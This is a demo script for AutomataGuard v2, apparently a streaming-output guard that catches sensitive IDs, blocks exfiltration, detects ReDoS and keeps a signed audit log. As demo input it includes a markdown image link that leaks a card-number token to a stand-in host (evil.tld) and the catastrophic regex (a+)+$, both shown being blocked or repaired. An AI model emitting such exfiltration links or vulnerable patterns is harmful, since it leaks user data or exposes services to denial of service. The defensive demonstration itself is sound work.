# AutomataGuard v2 — 90-Second Live Demo Script

**Live URL:** [https://automataguard.wind-board.workers.dev](https://automataguard.wind-board.workers.dev)  
**Repo:** [https://github.com/Abhiram-Mukkamala/automataguard](https://github.com/Abhiram-Mukkamala/automataguard)  
**Setup:** Incognito Chrome at 100% zoom (`1440x900`), notifications off, `/` (Overview) loaded cleanly.

- **0:00–0:15 (Overview Masthead & Live Mini-Proof):** Show the `/` landing page live embedded proof running real `packages/core` in-browser (`0 native RegExp`, `0.059 ms` ReDoS pass, `0 chars` idle holdback). Click `Load & Run in Workbench` on **CASE-01**.
- **0:15–0:45 (1-Byte SSE Zero-Idle Streaming & Adversarial Guards):** Stream CASE-01 1 byte at a time. Call out `0 chars` idle holdback vs 256-char blind buffer, Verhoeff + Mod-36 GSTIN + Base64 + BPE (`mcjrx4`) catches, while Devanagari `क्‌ष` and the 40-char git SHA survive untouched.
- **0:45–0:65 (Zero-Click Markdown Exfiltration Firewall):** Toggle local AEAD Detokenizer. Normal prose hydrates safely from non-extractable `AES-256-GCM`; `![ok](https://evil.tld/collect?leak=[PAN_1])` hits crimson `EXFIL_BLOCKED` backed by live `img-src 'self' data:` CSP.
- **0:65–0:90 (ReDoS Formal Proof & Tamper-Evident Audit):** Switch to **CASE-03** (`(a+)+$`): watch Spencer VM hit its step cap while Lazy-DFA completes in sub-ms time -> click `Auto-Repair` -> highlight emerald `EXACT_EQUIVALENT`. Jump to `Audit & SARIF Verifier` -> click `Tamper 1 Byte & Verify` (crimson `Ed25519` failure at exact `seq`) -> click `Export SARIF 2.1.0`. Close: "169 tests green in CI, thin Kotlin SDK, live on Cloudflare Workers."
